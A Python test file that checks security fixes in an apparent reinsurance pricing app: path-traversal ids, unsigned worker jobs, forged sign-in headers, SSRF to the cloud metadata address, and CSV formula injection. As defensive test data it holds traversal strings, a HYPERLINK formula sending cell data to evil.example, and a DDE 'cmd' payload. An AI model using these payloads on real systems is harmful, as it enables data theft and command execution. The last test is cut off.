"""Security: fixes made after the review of the first round of security changes.

Each block shows the attack is refused and the normal case still works:
a programme id cannot become a path, pricing-settings saves record the signed-in
user, the compute worker refuses unsigned jobs, sign-in needs the proxy secret and
reads one identity header, the SQL address may name an account but not a password,
an operator-named AI host can be http or sit behind an egress proxy only when the
deployment says so, exports open as text, and the shipped files match the docs.
"""

from __future__ import annotations

import base64
import csv
import hashlib
import io
import json
import re
import socket
import uuid
from datetime import datetime, timezone
from pathlib import Path

import httpx
import numpy as np
import pytest
from fastapi.testclient import TestClient
from starlette.requests import Request
from starlette.responses import Response

import app.db.database as dbmod
import app.main as main_mod
import app.worker_app as worker_mod
from app.adapters.verisk_touchstone import SynergyStudioAuthClient, TouchstoneConfig, VeriskTouchstoneClient
from app.db.database import get_data_dir, get_session, init_engine
from app.db.models import LineageManifestRecord, SimSetRecord
from app.engine.sim_generator import YeltTable
from app.main import SIM_STORE, app
from app.models.domain import RunManifest
from app.models.enums import SimSetFormat
from app.services import cat_model_recipes, llm_router, outbound_urls
from app.services.actor_identity import ActorIdentity, reset_request_identity, set_request_identity
from app.services.cat_model_connections import _validate_endpoint_destination
from app.services.lineage import LineageRegistry
from app.services.node_outputs import yelt_export_bytes
from app.services.outbound_urls import OutboundUrlError, check_outbound_url
from app.services.region_taxonomy import (
    RegionDefinition,
    RegionTaxonomyConfig,
    export_region_taxonomy_csv,
    parse_region_taxonomy_csv,
)
from app.services.safe_ids import is_safe_file_id
from app.services.sim_sets import _sim_parquet_path
from app.worker_app import worker_app

REPO = Path(main_mod.__file__).resolve().parents[2]
client = TestClient(app)

PROXY_SECRET = "sec-review-proxy-secret-7c1d9e2f4a6b"
ALICE = "alice.junior@corp.com"
METADATA_IP = "169.254.169.254"

_AUTH_ENV = (
    "KRAKEN_AUTH_MODE",
    "KRAKEN_AUTH_PROXY_SECRET",
    "KRAKEN_TRUSTED_PROXY_CIDRS",
    "KRAKEN_AUTH_USER_HEADER",
    "KRAKEN_API_KEYS_JSON",
    "KRAKEN_API_KEYS_FILE",
    "KRAKEN_ALLOW_UNAUTHENTICATED_LAN",
)
_AI_ENV = (
    "ROARING_LION_AI_BASE_URL",
    "ROARING_LION_MODAL_BASE_URL",
    "MODAL_BASE_URL",
    "KRAKEN_AI_ALLOWED_HOSTS",
    "KRAKEN_AI_HOSTS_RESOLVED_BY_PROXY",
    "KRAKEN_ALLOW_INSECURE_OUTBOUND",
    "KRAKEN_AI_DISABLED",
)


@pytest.fixture(autouse=True)
def _known_environment(monkeypatch):
    for name in (*_AUTH_ENV, *_AI_ENV):
        monkeypatch.delenv(name, raising=False)


def _stub_dns(monkeypatch, table: dict[str, list[str]]) -> None:
    """Answer name lookups from a table. Any other name does not resolve. Nothing leaves the machine."""

    def fake_getaddrinfo(host, *_args, **_kwargs):
        if host not in table:
            raise socket.gaierror(-2, "Name or service not known")
        return [(socket.AF_INET, socket.SOCK_STREAM, 6, "", (ip, 0)) for ip in table[host]]

    monkeypatch.setattr(outbound_urls.socket, "getaddrinfo", fake_getaddrinfo)


def _sso(monkeypatch, user: str = ALICE) -> dict[str, str]:
    monkeypatch.setenv("KRAKEN_AUTH_MODE", "trusted_proxy")
    monkeypatch.setenv("KRAKEN_AUTH_PROXY_SECRET", PROXY_SECRET)
    return {"X-Kraken-Proxy-Secret": PROXY_SECRET, "X-Auth-Request-User": user}


@pytest.fixture
def isolated_db(tmp_path):
    original_engine = dbmod._engine
    original_session = dbmod._SessionLocal
    dbmod._engine = None
    dbmod._SessionLocal = None
    init_engine(f"sqlite:///{tmp_path / 'review.db'}")
    try:
        yield
    finally:
        if dbmod._engine is not None:
            dbmod._engine.dispose()
        dbmod._engine = original_engine
        dbmod._SessionLocal = original_session


# ── A programme id cannot become a file path ──────────────────────────────────


def _contract_body(**extra) -> dict:
    return {
        "cedentName": "SecReview Mutual",
        "programmeName": "SecReview Tower",
        "treatyYear": 2027,
        "renewalPeriod": "J27",
        "status": "QUOTED",
        "limit": 20.0,
        "attachment": 20.0,
        "depositPremium": 4.0,
        "layers": [
            {"layerCode": "L1", "name": "Working", "limit": 20.0, "attachment": 20.0, "depositPremium": 4.0, "signedLine": 0.5},
        ],
        **extra,
    }


@pytest.mark.parametrize(
    "bad_id",
    [
        "zz/../../escaped_bypass",
        "../escaped",
        "..",
        ".hidden",
        "a/b",
        "a\\b",
        "/abs/path",
        "a b",
        "a\nb",
        "x" * 65,
    ],
)
def test_a_programme_id_that_is_not_a_plain_name_is_refused(bad_id: str):
    before = {row["programmeId"] for row in client.get("/api/contracts").json()}
    res = client.post("/api/contracts", json=_contract_body(programmeId=bad_id))
    assert res.status_code == 422, res.text
    assert "programme ID" in res.json()["detail"]
    assert {row["programmeId"] for row in client.get("/api/contracts").json()} == before


def test_a_plain_programme_id_is_still_accepted():
    pid = f"sec-rev_ok.{uuid.uuid4().hex[:8]}"
    res = client.post("/api/contracts", json=_contract_body(programmeId=pid))
    try:
        assert res.status_code == 200, res.text
        assert res.json()["programmeId"] == pid
    finally:
        client.delete(f"/api/contracts/{pid}", params={"purgeCompletely": True, "forceBound": True})


def _tiny_yelt(sim_set_id: str) -> YeltTable:
    return YeltTable(
        sim_set_id=sim_set_id,
        name="sec review probe",
        event_catalog_id="SEC_REVIEW",
        num_trials=10,
        currency="USD",
        trial_ids=np.array([1, 2], dtype=np.uint32),
        event_ids=np.array([11, 12], dtype=np.uint64),
        day_of_year=np.array([200, 210], dtype=np.uint16),
        rp_ids=np.array([0, 0], dtype=np.int32),
        losses=np.array([1.5, 2.5], dtype=np.float64),
        content_hash="sec-review",
    )


@pytest.mark.parametrize(
    "bad_id",
    ["sim-shadow-comp-study-1-zz/../../sec_review_escaped", "../sec_review_escaped", "..", "a/b", "a b", ".x"],
)
def test_a_sim_set_is_never_written_outside_its_folder(bad_id: str):
    data_dir = get_data_dir()
    sim_dir = data_dir / "sim_sets"
    before = sorted(p.name for p in sim_dir.iterdir()) if sim_dir.exists() else []
    escaped = [data_dir / "sec_review_escaped.parquet", data_dir.parent / "sec_review_escaped.parquet"]
    with pytest.raises(ValueError):
        _sim_parquet_path(bad_id)
    with get_session() as db:
        with pytest.raises(ValueError):
            SIM_STORE._persist(db, _tiny_yelt(bad_id), SimSetFormat.YELT, is_industry=False)
        db.rollback()
        assert db.get(SimSetRecord, bad_id) is None
    assert not any(path.exists() for path in escaped)
    assert sorted(p.name for p in sim_dir.iterdir()) == before


def test_a_normal_sim_set_still_saves_and_discard_stays_inside_the_folder(tmp_path):
    sid = f"sim-sec-review-{uuid.uuid4().hex[:8]}"
    expected = (get_data_dir() / "sim_sets" / f"{sid}.parquet").resolve()
    outside = tmp_path / "keep-me.parquet"
    outside.write_bytes(b"NOT A SIM SET")
    try:
        with get_session() as db:
            rec = SIM_STORE._persist(db, _tiny_yelt(sid), SimSetFormat.YELT, is_industry=False)
            db.commit()
            assert Path(rec.parquet_path).resolve() == expected
        assert expected.is_file()

        # A record that points somewhere else must not make discard delete that file.
        with get_session() as db:
            db.get(SimSetRecord, sid).parquet_path = str(outside)
            db.commit()
        SIM_STORE.discard_sim_set(sid)
        assert outside.read_bytes() == b"NOT A SIM SET"
        assert not expected.exists()
        with get_session() as db:
            assert db.get(SimSetRecord, sid) is None
    finally:
        SIM_STORE.discard_sim_set(sid)
        expected.unlink(missing_ok=True)


def test_shadow_sim_ids_use_a_safe_token_for_programme_ids_saved_before_the_check():
    assert cat_model_recipes._file_token("prog-syn-001") == "prog-syn-001"
    for legacy in ("zz/../../escaped", "Old Programme 24", "..", "x" * 200):
        token = cat_model_recipes._file_token(legacy)
        assert is_safe_file_id(token) and len(token) <= 64
        assert is_safe_file_id(f"sim-shadow-comp-study-0a57e6a0-{token}")
    assert cat_model_recipes._file_token("a/b") != cat_model_recipes._file_token("a_b")


# ── Pricing-settings saves record the signed-in user ──────────────────────────


def _fund_body(**extra) -> dict:
    return {
        "collateralYieldPct": 0.02,
        "managementFeePct": 0,
        "performanceFeePct": 0,
        "performanceHurdlePct": 0,
        **extra,
    }


def test_a_typed_name_cannot_replace_the_signed_in_user_on_a_pricing_settings_save(isolated_db, monkeypatch):
    headers = _sso(monkeypatch)
    saved = client.put(
        "/api/settings/fund-assumptions",
        json=_fund_body(enteredName="Chief Risk Officer"),
        headers={**headers, "X-Kraken-Actor-Name": "Chief Risk Officer"},
    )
    assert saved.status_code == 200, saved.text
    assert saved.json()["history"][0]["enteredName"] == ALICE

    rows = client.get("/api/audit/events", params={"eventType": "SETTINGS_CHANGE"}, headers=headers).json()["items"]
    fund_rows = [row for row in rows if row["summary"] == "Pricing settings saved"]
    assert len(fund_rows) == 1
    assert fund_rows[0]["actorName"] == ALICE
    assert "Chief Risk Officer" not in json.dumps(rows)

    # A name that would fail the typed-name rule does not block a signed-in save either.
    again = client.put("/api/settings/fund-assumptions", json=_fund_body(enteredName="12345"), headers=headers)
    assert again.status_code == 200, again.text
    assert again.json()["history"][0]["enteredName"] == ALICE


def test_a_typed_name_is_still_recorded_when_nobody_is_signed_in(isolated_db):
    saved = client.put("/api/settings/fund-assumptions", json=_fund_body(enteredName="Alex Binder"))
    assert saved.status_code == 200, saved.text
    row = saved.json()["history"][0]
    assert row["enteredName"] == "Alex Binder"
    assert row["nameUnverified"] is True
    bad = client.put("/api/settings/fund-assumptions", json=_fund_body(enteredName="12345"))
    assert bad.status_code == 422


# ── The compute worker refuses unsigned jobs ──────────────────────────────────


@pytest.fixture
def worker_client(monkeypatch):
    for name in ("KRAKEN_WORKER_SECRET", "KRAKEN_REQUIRE_WORKER_SECRET", "KRAKEN_DEV_NO_AUTH"):
        monkeypatch.delenv(name, raising=False)

    def explode(_payload):
        raise AssertionError("an unsigned job reached the executor")

    monkeypatch.setattr(worker_mod, "execute_calc_payload", explode)
    monkeypatch.setattr(worker_mod, "execute_optimizer_payload", explode)
    return TestClient(worker_app)


@pytest.mark.parametrize("path", ["/internal/v1/calc", "/internal/v1/optimizer"])
def test_worker_with_no_secret_refuses_every_job(worker_client, path: str):
    res = worker_client.post(path, content=b"{}")
    assert res.status_code == 503, res.text
    assert "KRAKEN_WORKER_SECRET" in res.json()["detail"]
    health = worker_client.get("/internal/v1/health").json()
    assert health["hmacAuthEnabled"] is False
    assert health["hmacAuthRequired"] is True


@pytest.mark.parametrize("path", ["/internal/v1/calc", "/internal/v1/optimizer"])
def test_worker_with_a_secret_refuses_an_unsigned_job(worker_client, monkeypatch, path: str):
    monkeypatch.setenv("KRAKEN_WORKER_SECRET", "sec-review-worker-secret-0123456789abcdef")
    assert worker_client.post(path, content=b"{}").status_code == 401


def test_worker_runs_unsigned_only_with_the_developer_flag_and_never_on_an_appliance(worker_client, monkeypatch):
    monkeypatch.setenv("KRAKEN_DEV_NO_AUTH", "1")
    ran: list[dict] = []
    monkeypatch.setattr(worker_mod, "execute_calc_payload", lambda payload: ran.append(payload) or {"ok": True})
    ok = worker_client.post("/internal/v1/calc", content=b'{"probe": 1}')
    assert ok.status_code == 200, ok.text
    assert ran == [{"probe": 1}]
    assert worker_client.get("/internal/v1/health").json()["hmacAuthRequired"] is False

    monkeypatch.setattr(worker_mod, "APPLIANCE_LOCKED", True)
    assert worker_client.post("/internal/v1/calc", content=b'{"probe": 2}').status_code == 503
    assert ran == [{"probe": 1}]

    monkeypatch.setattr(worker_mod, "APPLIANCE_LOCKED", False)
    monkeypatch.setenv("KRAKEN_REQUIRE_WORKER_SECRET", "1")
    assert worker_client.post("/internal/v1/calc", content=b'{"probe": 3}').status_code == 503


# ── Sign-in needs the proxy secret and reads one identity header ──────────────

_PROBE = "/api/audit/events"


def test_an_address_list_with_no_secret_does_not_turn_sign_in_on(monkeypatch):
    monkeypatch.setenv("KRAKEN_AUTH_MODE", "trusted_proxy")
    monkeypatch.setenv("KRAKEN_TRUSTED_PROXY_CIDRS", "0.0.0.0/0,::/0")
    assert main_mod._is_auth_configured() is False
    res = client.get(_PROBE, headers={"X-Auth-Request-User": "ceo@corp.com"})
    assert res.status_code == 503, res.text
    assert "KRAKEN_AUTH_PROXY_SECRET" in res.json()["detail"]
    assert client.get("/api/system/deployment-status").json()["authConfigured"] is False

    monkeypatch.setenv("KRAKEN_AUTH_PROXY_SECRET", "CHANGE_ME_64_HEX_PROXY_SHARED_SECRET")
    assert main_mod._is_auth_configured() is False
    assert client.get(_PROBE, headers={"X-Auth-Request-User": "ceo@corp.com"}).status_code == 503


def test_the_secret_alone_signs_a_user_in(monkeypatch):
    headers = _sso(monkeypatch)
    assert main_mod._is_auth_configured() is True
    assert client.get(_PROBE, headers=headers).status_code == 200
    assert client.get(_PROBE, headers={**headers, "X-Kraken-Proxy-Secret": "wrong"}).status_code == 401
    # A secret with characters outside ASCII is refused, not a server error.
    odd = [(key.encode(), value.encode()) for key, value in headers.items() if key != "X-Kraken-Proxy-Secret"]
    odd.append((b"X-Kraken-Proxy-Secret", "caf\u00e9".encode("utf-8")))
    assert client.get(_PROBE, headers=odd).status_code == 401


@pytest.mark.parametrize("header", ["X-Forwarded-User", "X-Auth-Request-Email", "X-Remote-User", "Remote-User"])
def test_only_the_configured_header_names_the_user(monkeypatch, header: str):
    _sso(monkeypatch)
    forged = {"X-Kraken-Proxy-Secret": PROXY_SECRET, header: "ceo@corp.com"}
    res = client.get(_PROBE, headers=forged)
    assert res.status_code == 401, res.text

    # The gateway's own header name works once the deployment names it.
    monkeypatch.setenv("KRAKEN_AUTH_USER_HEADER", header)
    assert client.get(_PROBE, headers=forged).status_code == 200
    # And then the default header is not read.
    assert (
        client.get(_PROBE, headers={"X-Kraken-Proxy-Secret": PROXY_SECRET, "X-Auth-Request-User": ALICE}).status_code
        == 401
    )


# ── API answers carry a content policy and are not cached ─────────────────────


def _headers_for(path: str, media_type: str) -> dict[str, str]:
    scope = {
        "type": "http",
        "method": "GET",
        "path": path,
        "headers": [],
        "query_string": b"",
        "scheme": "http",
        "server": ("testserver", 80),
    }
    response = Response(content=b"x", media_type=media_type)
    main_mod._apply_security_headers(Request(scope), response, "req-1")
    return {key.lower(): value for key, value in response.headers.items()}


def test_api_json_is_never_cached_and_may_load_nothing():
    res = client.get("/api/health")
    assert res.status_code == 200
    assert res.headers["cache-control"] == "no-store"
    csp = res.headers["content-security-policy"]
    assert "default-src 'none'" in csp and "frame-ancestors 'none'" in csp
    assert "script-src" not in csp and "unsafe" not in csp


def test_tear_sheet_html_allows_its_print_button_and_no_other_script():
    headers = _headers_for("/api/exports/programme-tearsheet/prog-syn-001", "text/html")
    csp = headers["content-security-policy"]
    digest = base64.b64encode(hashlib.sha256(b"window.print()").digest()).decode()
    assert f"script-src 'unsafe-hashes' 'sha256-{digest}'" in csp
    assert "default-src 'none'" in csp and "frame-ancestors 'none'" in csp
    script_part = next(part for part in csp.split(";") if part.strip().startswith("script-src"))
    assert "'unsafe-inline'" not in script_part and "'unsafe-eval'" not in script_part and "http" not in script_part
    assert headers["cache-control"] == "no-store"

    # The policy matches the pages: the only inline handler they carry is the print button.
    source = (REPO / "backend/app/services/exports.py").read_text(encoding="utf-8")
    handlers = set(re.findall(r"""\bon[a-z]+\s*=\s*["']([^"']*)["']""", source))
    assert handlers == {"window.print()"}
    assert "<script" not in source


def test_interactive_api_docs_are_left_out_of_the_policy():
    headers = _headers_for("/docs", "text/html")
    assert "content-security-policy" not in headers
    assert headers["x-content-type-options"] == "nosniff"


# ── A bad typed name is a 422, not a server error ─────────────────────────────


def test_a_bad_typed_name_on_a_claim_is_refused_cleanly_and_writes_nothing():
    created = client.post("/api/contracts", json=_contract_body())
    assert created.status_code == 200, created.text
    pid = created.json()["programmeId"]
    body = {
        "claimNo": f"SECR-{uuid.uuid4().hex[:8]}",
        "programmeId": pid,
        "eventName": "Security Review Storm",
        "occurrenceDatetime": "2027-09-01T00:00:00Z",
        "regionPerilKey": "US-FL-HU",
        "groundUpLoss": 12.5,
    }
    try:
        bad = client.post("/api/claims", json={**body, "enteredName": "12345"})
        assert bad.status_code == 422, bad.text
        assert client.get("/api/claims", params={"programmeId": pid}).json() == []

        good = client.post("/api/claims", json={**body, "enteredName": "Alex Binder"})
        assert good.status_code == 200, good.text
        claim_id = good.json()["claimId"]

        bad_delete = client.delete(f"/api/claims/{claim_id}", params={"enteredName": "12345"})
        assert bad_delete.status_code == 422, bad_delete.text
        assert len(client.get("/api/claims", params={"programmeId": pid}).json()) == 1
    finally:
        client.delete(f"/api/contracts/{pid}", params={"purgeCompletely": True, "forceBound": True})


# ── A manifest returned by a compute worker belongs to the signed-in caller ───


def _worker_manifest(claims_verified: bool) -> RunManifest:
    return RunManifest(
        manifest_id=f"man-secreview-{uuid.uuid4().hex[:10]}",
        run_type="OPTIMIZER_SOLVE",
        created_at=datetime.now(timezone.utc),
        actor="worker-node-7",
        input_hashes={},
        parameters={"actor_verified": True, "actor_source": "sso"} if claims_verified else {"note": "probe"},
        output_hash="0" * 16,
        breadcrumb=[],
    )


def _stored_manifest(manifest_id: str) -> tuple[str | None, str, dict]:
    with get_session() as db:
        rec = db.get(LineageManifestRecord, manifest_id)
        assert rec is not None
        return rec.actor_name, rec.actor, json.loads(rec.parameters_json)


def _delete_manifest(manifest_id: str) -> None:
    with get_session() as db:
        rec = db.get(LineageManifestRecord, manifest_id)
        if rec is not None:
            db.delete(rec)
            db.commit()


def test_a_worker_manifest_is_attributed_to_the_signed_in_caller():
    registry = LineageRegistry(persist=True)
    manifest = _worker_manifest(claims_verified=False)
    token = set_request_identity(ActorIdentity(name=ALICE, address="8.8.8.8", verified=True))
    try:
        registry.save_manifest(manifest)
    finally:
        reset_request_identity(token)
    try:
        actor_name, actor, params = _stored_manifest(manifest.manifest_id)
        assert actor_name == ALICE and actor == ALICE
        assert params["actor_verified"] is True and params["actor_source"] == "sso"
    finally:
        _delete_manifest(manifest.manifest_id)


def test_a_worker_manifest_cannot_claim_a_sign_in_that_did_not_happen():
    registry = LineageRegistry(persist=True)
    for identity in (None, ActorIdentity(name="Typed Name", address="8.8.8.8", verified=False)):
        manifest = _worker_manifest(claims_verified=True)
        token = set_request_identity(identity) if identity is not None else None
        try:
            registry.save_manifest(manifest)
        finally:
            if token is not None:
                reset_request_identity(token)
        try:
            actor_name, actor, params = _stored_manifest(manifest.manifest_id)
            assert actor_name is None and actor == "worker-node-7"
            assert params["actor_verified"] is False and params["actor_source"] == "entered"
        finally:
            _delete_manifest(manifest.manifest_id)


# ── The SQL address may name an account, never a password ─────────────────────

PLACEHOLDER_AIR_SQL = "mssql+pyodbc://svc_ro@sql-air.company.internal/AIRExposure?driver=ODBC+Driver+18+for+SQL+Server"


def test_the_settings_page_example_for_the_air_sql_address_is_accepted():
    # The same text the form shows as its example.
    page = (REPO / "frontend/src/pages/SettingsPage.tsx").read_text(encoding="utf-8")
    assert PLACEHOLDER_AIR_SQL in page
    assert (
        _validate_endpoint_destination(PLACEHOLDER_AIR_SQL, field_name="airSqlServerUri", sql_server=True)
        == PLACEHOLDER_AIR_SQL
    )


@pytest.mark.parametrize(
    "value",
    [
        "mssql+pyodbc://sa:pw@sql.corp.example/db",
        "mssql+pyodbc://sa:@sql.corp.example/db",
        "mssql+pyodbc://:pw@sql.corp.example/db",
        "mssql+pyodbc://a@b@sql.corp.example/db",
        "mssql+pyodbc://user%2Fx@sql.corp.example/db",
        "mssql+pyodbc://@sql.corp.example/db",
        "mssql+pyodbc://svc_ro@169.254.169.254/db",
        "mssql+pyodbc://svc_ro@metadata.google.internal/db",
    ],
)
def test_the_air_sql_address_still_refuses_passwords_odd_names_and_bad_hosts(value: str):
    with pytest.raises(ValueError):
        _validate_endpoint_destination(value, field_name="airSqlServerUri", sql_server=True)


@pytest.mark.parametrize(
    "field,kwargs,value",
    [
        ("rmsBaseUrl", {"require_http_url": True}, "https://svc_ro@rms.vendor.example/"),
        ("synergyTokenUrl", {"require_http_url": True}, "https://svc_ro@login.vendor.example/oauth/token"),
        ("airHost", {}, "https://svc_ro@touchstone.corp.example"),
        # An https address in the SQL field gets no exception either.
        ("airSqlServerUri", {"sql_server": True}, "https://svc_ro@sql.corp.example/db"),
    ],
)
def test_a_user_name_is_still_refused_in_every_web_address(field: str, kwargs: dict, value: str):
    with pytest.raises(ValueError) as caught:
        _validate_endpoint_destination(value, field_name=field, **kwargs)
    assert "user name or password" in str(caught.value)


def test_allow_username_does_nothing_for_a_scheme_that_was_not_named():
    with pytest.raises(OutboundUrlError):
        check_outbound_url("https://svc_ro@example.com/", allow_username=True, resolve=False)


# ── An operator-named AI host: http and proxy-side lookup are explicit choices ─


def test_an_exact_named_ai_host_behind_an_egress_proxy_needs_the_switch(monkeypatch):
    _stub_dns(monkeypatch, {})
    monkeypatch.setenv("KRAKEN_AI_ALLOWED_HOSTS", "gateway.corp.example,.suffix.example")
    url = "https://gateway.corp.example/v1/chat/completions"

    refused = llm_router.ai_endpoint_problem(url)
    assert "could not be looked up" in refused
    assert "KRAKEN_AI_HOSTS_RESOLVED_BY_PROXY" in refused

    monkeypatch.setenv("KRAKEN_AI_HOSTS_RESOLVED_BY_PROXY", "1")
    assert llm_router.ai_endpoint_problem(url) == ""
    # Only an exact named host gets this. A host approved by suffix, or not approved, does not.
    assert "could not be looked up" in llm_router.ai_endpoint_problem("https://x.suffix.example/v1")
    assert "not on the approved list" in llm_router.ai_endpoint_problem("https://evil.example/v1")


def test_the_proxy_switch_never_lets_a_named_host_reach_metadata(monkeypatch):
    monkeypatch.setenv("KRAKEN_AI_ALLOWED_HOSTS", "gateway.corp.example")
    monkeypatch.setenv("KRAKEN_AI_HOSTS_RESOLVED_BY_PROXY", "1")
    _stub_dns(monkeypatch, {"gateway.corp.example": [METADATA_IP]})
    assert "metadata" in llm_router.ai_endpoint_problem("https://gateway.corp.example/v1")
    _stub_dns(monkeypatch, {"gateway.corp.example": ["10.20.30.40"]})
    assert llm_router.ai_endpoint_problem("https://gateway.corp.example/v1") == ""


def test_plain_http_needs_both_an_exact_named_host_and_the_insecure_switch(monkeypatch):
    _stub_dns(monkeypatch, {"vllm.corp.internal": ["10.1.2.3"], "x.suffix.example": ["8.8.4.4"]})
    url = "http://vllm.corp.internal:8000/v1/chat/completions"
    monkeypatch.setenv("ROARING_LION_AI_BASE_URL", "http://vllm.corp.internal:8000/v1")
    monkeypatch.setenv("KRAKEN_AI_ALLOWED_HOSTS", ".suffix.example")

    assert "https://" in llm_router.ai_endpoint_problem(url)

    monkeypatch.setenv("KRAKEN_ALLOW_INSECURE_OUTBOUND", "1")
    assert llm_router.ai_endpoint_problem(url) == ""
    # The switch does not open http for anything the deployment did not name exactly.
    assert "https://" in llm_router.ai_endpoint_problem("http://x.suffix.example/v1")
    assert "https://" in llm_router.ai_endpoint_problem("http://api.openai.com/v1")
    assert llm_router.ai_endpoint_problem("http://evil.example/v1") != ""
    # And a named http host that resolves to a metadata address is still refused.
    _stub_dns(monkeypatch, {"vllm.corp.internal": [METADATA_IP]})
    assert "metadata" in llm_router.ai_endpoint_problem(url)


def test_the_shared_check_keeps_http_closed_unless_the_caller_vouches_for_the_host(monkeypatch):
    monkeypatch.setenv("KRAKEN_ALLOW_INSECURE_OUTBOUND", "1")
    with pytest.raises(OutboundUrlError):
        check_outbound_url("http://8.8.4.4/v1", resolve=False)
    assert check_outbound_url("http://8.8.4.4/v1", resolve=False, allow_http_host=True)
    monkeypatch.delenv("KRAKEN_ALLOW_INSECURE_OUTBOUND")
    with pytest.raises(OutboundUrlError):
        check_outbound_url("http://8.8.4.4/v1", resolve=False, allow_http_host=True)


# ── Live cat-model calls are checked again just before they connect ───────────


def test_touchstone_and_synergy_refuse_a_bad_address_before_any_connection(monkeypatch):
    _stub_dns(monkeypatch, {"touchstone.corp.example": [METADATA_IP]})

    def no_network(*_args, **_kwargs):
        raise AssertionError("a connection was attempted")

    monkeypatch.setattr(httpx, "Client", no_network)
    for host in (METADATA_IP, "touchstone.corp.example", "never-resolves.corp.example"):
        with pytest.raises(OutboundUrlError):
            VeriskTouchstoneClient(TouchstoneConfig(host=host)).call("GetBusinessUnits", {})
        cfg = TouchstoneConfig(
            host="ok.corp.example",
            synergy_token_url=f"https://{host}/oauth/token",
            synergy_client_id="id",
            synergy_client_secret="secret-value",
        )
        with pytest.raises(OutboundUrlError):
            SynergyStudioAuthClient(cfg).get_access_token()


def test_touchstone_still_calls_a_good_address_and_does_not_follow_redirects(monkeypatch):
    _stub_dns(monkeypatch, {"touchstone.corp.example": ["10.9.8.7"]})
    seen: dict = {}

    class FakeClient:
        def __init__(self, **kwargs):
            seen["kwargs"] = kwargs

        def __enter__(self):
            return self

        def __exit__(self, *_exc):
            return False

        def post(self, url, **_kwargs):
            seen["url"] = url
            return httpx.Response(200, content=b"<ok/>", request=httpx.Request("POST", url))

    monkeypatch.setattr(httpx, "Client", FakeClient)
    out = VeriskTouchstoneClient(TouchstoneConfig(host="touchstone.corp.example")).call("GetBusinessUnits", {})
    assert out == b"<ok/>"
    assert seen["url"].startswith("https://touchstone.corp.example/")
    assert seen["kwargs"]["follow_redirects"] is False


class _Connected(Exception):
    pass


@pytest.fixture
def rdm_pull(monkeypatch):
    """Run a live RDM pull against a fake SQL driver. Returns (pull, list of connection attempts)."""
    import sys
    import types

    from app.services import cat_model_connections, rdm_connector

    attempts: list[str] = []

    def fake_connect(conn_str, **_kwargs):
        attempts.append(conn_str)
        raise _Connected()

    monkeypatch.setitem(sys.modules, "pyodbc", types.SimpleNamespace(connect=fake_connect))
    for name in ("RMS_RDM_HOST", "RMS_RDM_DATABASE", "RMS_RDM_USERNAME", "RMS_RDM_PASSWORD"):
        monkeypatch.delenv(name, raising=False)

    def pull(host: str):
        monkeypatch.setattr(
            cat_model_connections, "_load_raw_doc", lambda: {"rms_rdm_host": host, "rms_rdm_database": "RDM"}
        )
        return rdm_connector.pull_from_rms_rdm(
            rdm_connector.RdmPullRequest(analysis_id=7), sim_store=None, lineage=None
        )

    return pull, attempts


@pytest.mark.parametrize("host", [METADATA_IP, "rdm.corp.example", "never-resolves.corp.example", "sql.corp.example,1433;x=y"])
def test_an_rdm_pull_checks_the_sql_server_again_before_it_connects(rdm_pull, monkeypatch, host: str):
    # rdm.corp.example was fine when saved and now resolves to the metadata address.
    _stub_dns(monkeypatch, {"rdm.corp.example": [METADATA_IP]})
    pull, attempts = rdm_pull
    with pytest.raises(ValueError):
        pull(host)
    assert attempts == []


def test_an_rdm_pull_still_connects_to_a_good_sql_server(rdm_pull, monkeypatch):
    _stub_dns(monkeypatch, {"rdm.corp.example": ["10.4.5.6"]})
    pull, attempts = rdm_pull
    with pytest.raises(_Connected):
        pull("rdm.corp.example")
    assert len(attempts) == 1 and "SERVER={rdm.corp.example}" in attempts[0]


# ── A refused location upload is a 422, not a server error ────────────────────


def test_a_location_upload_refused_by_the_store_is_a_clean_422(monkeypatch):
    import app.exposure.edm_ingest as edm_ingest

    def refuse(*_args, **_kwargs):
        raise ValueError("This location folder is already used by a different client or EDM name.")

    monkeypatch.setattr(edm_ingest, "ingest_ert_fast_parquet", refuse)
    quiet = TestClient(app, raise_server_exceptions=False)
    res = quiet.post(
        "/api/exposure/edm/ingest",
        data={"edmName": "SecReview EDM"},
        files={"file": ("locations.parquet", b"PAR1 not really parquet", "application/octet-stream")},
    )
    assert res.status_code == 422, res.text
    assert "already used" in res.json()["detail"]


# ── Exports open as text in a spreadsheet ─────────────────────────────────────

FORMULA_LABEL = '=HYPERLINK("http://evil.example/?"&A1,"SECR_LABEL")'


def test_region_taxonomy_csv_neutralises_formulas_and_imports_back_unchanged():
    taxonomy = RegionTaxonomyConfig(
        active=True,
        regions=[
            RegionDefinition(region_code="GULF", label=FORMULA_LABEL, country="US", areas=["TX", "AL", "MS"]),
            RegionDefinition(region_code="NORTHEAST", label="Northeast states", country="US", areas=["NY", "NJ"]),
            RegionDefinition(region_code="QUOTED", label="'Already quoted", country="US", areas=["FL"]),
        ],
    )
    text = export_region_taxonomy_csv(taxonomy)
    rows = list(csv.reader(io.StringIO(text)))
    labels = {row[0]: row[1] for row in rows[1:]}
    assert labels["GULF"] == "'" + FORMULA_LABEL
    assert labels["NORTHEAST"] == "Northeast states"
    assert not any(cell.startswith(("=", "+", "-", "@")) for row in rows for cell in row)

    back = {region.region_code: region for region in parse_region_taxonomy_csv(text)}
    assert back["GULF"].label == FORMULA_LABEL
    assert back["GULF"].areas == ["TX", "AL", "MS"]
    assert back["NORTHEAST"].label == "Northeast states"
    # A label that really starts with a quote keeps it.
    assert back["QUOTED"].label == "'Already quoted"


def test_yelt_csv_export_neutralises_formula_like_region_names_and_keeps_numbers():
    table = _tiny_yelt("sim-sec-review-export")
    table.region_peril_keys = ["=cmd|' /C calc'!A0", "US-FL-HU"]
    table.rp_ids = np.array([0, 1], dtype=np.int32)

    rows = list(csv.reader(io.StringIO(yelt_export_bytes(table, "csv").decode("utf-8"))))
    assert rows[0] == ["trial_id", "event_id", "day_of_year", "region_peril", "loss_amount"]
    assert rows[1][3] == "'=cmd|' /C calc'!A0"
    assert rows[2][3] == "US-FL-HU"
    assert [float(row[4]) for row in rows[1:]] == [1.5, 2.5]

    import pyarrow.parquet as pq

    stored = pq.read_table(io.BytesIO(yelt_export_bytes(table, "parquet")))
    assert stored["region_peril"].to_pylist() == ["=cmd|' /C calc'!A0", "US-FL-HU"]


# ── The shipped files match what the docs tell customers to do ────────────────

_AI_VARS = (
    "KRAKEN_AI_DISABLED",
    "KRAKEN_AI_ALLOWED_HOSTS",
    "KRAKEN_AI_HOSTS_RESOLVED_BY_PROXY",
    "KRAKEN_ALLOW_INSECURE_OUTBOUND",
    "ROARING_LION_AI_BASE_URL",
)


def _read(rel: str) -> str:
    return (REPO / rel).read_text(encoding="utf-8")


def test_the_release_bundle_ships_every_file_its_own_docs_point_at():
